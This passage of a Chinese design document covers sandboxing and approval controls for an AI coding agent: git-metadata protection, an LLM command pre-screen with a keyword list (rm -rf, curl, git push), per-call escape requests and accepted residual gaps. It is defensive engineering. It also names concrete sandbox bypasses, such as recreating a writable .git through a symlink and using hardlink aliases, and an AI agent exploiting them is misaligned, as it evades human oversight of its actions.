  **复审修正（同日）**：初版只查 realpath 的 `.git` 段是单视角，`.git` 为符号链接
  （解析后无 `.git` 段）或 `--separate-git-dir`（gitdir 是非 `.git` 命名路径）时静默放行
  ——实测复现。`is_git_metadata_path` 改为三查任一命中即升：未解析拼写的 `.git` 段
  （按意图判）、realpath 的 `.git` 段（symlink 指进 `.git`）、resolved 目标落入
  `discover_git_metadata_paths` 发现的元数据目录（语义包含，与 OS 沙箱同一事实源）。
- **符号链接 `.git` = fail-closed（复审新增）**：bind mount 跟随链接，bwrap 只能保护链接
  目标、保不住链接 inode 本身（沙箱内可删链接后重建可写 `.git`，既有保护被整体击穿）。
  backend 声明 `protects_git_symlink`（Seatbelt true——实测 regex 拒删/拒重建链接本体、
  subpath deny 拒经由/绕过链接的内容写；bwrap false），facade 对不支持的 backend 在
  `bash()` 前置拒绝（错误指向 `sandbox=false`/host；未知 backend 缺省视为不支持，fail-closed
  ——与无 backend 拒绝同一哲学）。运行时指引按平台分叉（Linux 明示新仓库 init/clone 沙箱内
  可行），避免诱导模型无谓请求 `sandbox=false`。
- **已知残留（有意不做）**：硬链接别名共享 inode 可绕（两 backend，路径/挂载视角判定）——
  威胁模型是防意外与低成本逃逸，非对抗完备；bare `*.git` 目录名不匹配；树深处嵌套仓库若用
  `--separate-git-dir`，其外部 gitdir 对 resolve-only 发现不可见（与 Linux 嵌套残留同类）；
  `git push` 的破坏在远端，文件系统层管不住（网络不隔离），继续由预筛 "VCS 永不 safe" 轴
  兜底；用户环境 `GIT_DIR` 指向的目录几乎必然在 workspace 外，默认 deny 已覆盖。审计脚本
  新增 git 段（读 ok / 元数据写 DENY / 新仓库 init 按平台分叉），"git init + local commit"
  已从 generic 期望-ok 组移除。

## 6. 决策状态

### 已由 §1.1 优先级定的（本次 review）

- **P0 "出界"实现路径 = C**（失败后 LLM 裁决重跑）。A/B 因违反"能力第一"/不可靠出局。
- **网络 allowlist 移出活跃计划（§7）**：命令预筛的网络轴是标准 best-effort 答案，full
  allowlist 威胁模型门控。不采纳初稿"网络第一刚需"。
- **实施排序 = P0 分两步先行**（修宽 writable 集 + 沙箱内自动 → C 完整循环），P0.5 可并行。
- **phase3"发布/离机副作用永不 safe"收窄**到真·外泄；git push / 常规 install 不在其列。
- **混合模式复用 `fs_auto_safety` 演进**，不新造 `ApprovalMode`（倾向，未硬定）。
- **sandbox 模式 fs_auto_safety = 方案 b（三轴分治）**：文件轴沙箱物理兜（免审）；命令轴
  + 网络轴走一道命令预筛（LLM 软兜，判界内大规模破坏 + 离机外泄）。host 模式 fs_auto_safety
  维持预执行闸不变（§3.3 / §3.4）。
- **命令轴取保守版**：硬红线（blocklist + rm-target）维持窄；界内破坏主兜底是 **git +
  checkpoint 而非审批**，命令预筛只 flag 明显大规模/改历史/不可逆操作。**已知残留**：bash
  文件改动 `/rollback` 不可逆，未提交工作靠 git 兜（§3.3）。
- **沙箱逃逸 = per-call（§3.5）**：`bash` 加逃逸信号，**只做 per-call、不做持久化 allowlist**；
  agent 只能请求、人类确认；命令预筛不得把逃逸判成 safe-auto；**`auto` 档不强制人工**（随全局
  自动），其余档按 DANGEROUS 走人工。
- **fs 工具 out-of-scope 审批 = 两模式一致（§3.6 / §4 P0.5）**：放开 `_resolve` 硬 scope；
  **out-of-scope 写强制人工**（fs_auto / fs_auto_safety 不自动，`auto` 随全局），**读放行**
  （选项 B）。规则不按 tool-mode 分叉——fs 工具任何模式都不走沙箱。

### 仍需拍板

1. **`should_auto_approve` 如何感知沙箱**：tool-mode / 沙箱激活状态怎么透进 `PolicySet`
   或 `ToolInvocation`（当前 policy 不知道 tool-mode）。
2. **越界失败识别的可靠性下限**：stderr / 退出码识别不到的越界如何兜底（倾向 fail-closed
   转人工）。
3. **命令预筛的触发优化**：是否用廉价启发式（命令含 `rm -rf`/`git reset`/`git clean`/
   `curl`/`git push`/…）先过滤、只对疑似破坏或联网命令跑预筛以省 LLM 调用，还是每条都跑
   （准 vs 省的权衡）。另需定"大规模/不可逆破坏"的判定尺度（多少路径、是否含 `--hard`/`-fdx`）。
4. **fs out-of-scope 写的风险档**：用现成 `DANGEROUS` 还是新增专用档（语义更准但要铺开
   渲染/审计，见 §4 P0.5）。
5. **默认模式切换的兼容**：CLI 隐式默认已切 sandbox（无后端降级 host，见 §5.1 阶段4）。
   **仍待办**：SDK/headless 默认（当前仍 `host`）是否同步、跨主机 resume（沙箱模式 resume 到
   无后端主机是否也降级而非报错；含 `sandbox=false` 逃逸调用的历史条目如何重放）的行为。

## 7. 明确不做的 & 未来触发条件

- **网络 allowlist（外部网络收回）**：移出活跃计划。当前威胁模型（"会犯错的 agent"）下，
  命令预筛的网络轴（§3.3）就是**标准的 best-effort 答案**，不再视为"临时"。触发：威胁模型
  升级到需要**可证明的外泄边界 / 跑不可信代码**（与下方 deny-by-default / gVisor 同族）。
  届时保留的硬问题：Linux 上"宿主 loopback 可达 + 外部按 allowlist"的机制（veth+NAT 防火墙
  vs 用户态 proxy vs seccomp-unotify）、绕过面（不尊重 `HTTP_PROXY` 的工具、DNS 泄露、直连
  IP，决定 allowlist 强度上限）、allowlist 外目标如何转审批。`SandboxSpec` 预留网络策略字段
  即可低成本接回。
- **Landlock 降级（容器可用性）**：移出活跃计划。触发：sandbox 转容器内默认模式、bwrap 在
  K8s/devcontainer 失败率成为阻塞时。**当前答案：容器里 bwrap 起不来就回落 `--tool-mode
  host`**，不追求默认模式在所有容器开箱即用。`SandboxBackend.preexec` 接缝已就绪（纯 ctypes、
  无第三方依赖），届时只需实现 `preexec`（+ 老内核可选 `unshare --net`），门面无需改。
- **seccomp**：后置 backlog。触发：走向沙箱内完全免审批，或需跑主动逃逸的敌意代码。
  （依赖坑：libseccomp 绑定是 C 依赖会破坏纯 Python/Cython 打包，绕开需手写 BPF 并按架构
  维护 syscall 号；macOS 无需、Linux-only。）
- **deny-by-default 文件系统 / gVisor / microVM**：不做。触发：威胁模型升级到"防
  定向数据外泄 / 内核逃逸"。
- 现有 `SandboxBackend` / `SandboxSpec` 接缝已保证上述任一触发成立时都能低成本接回，
  无需现在预先兑现。
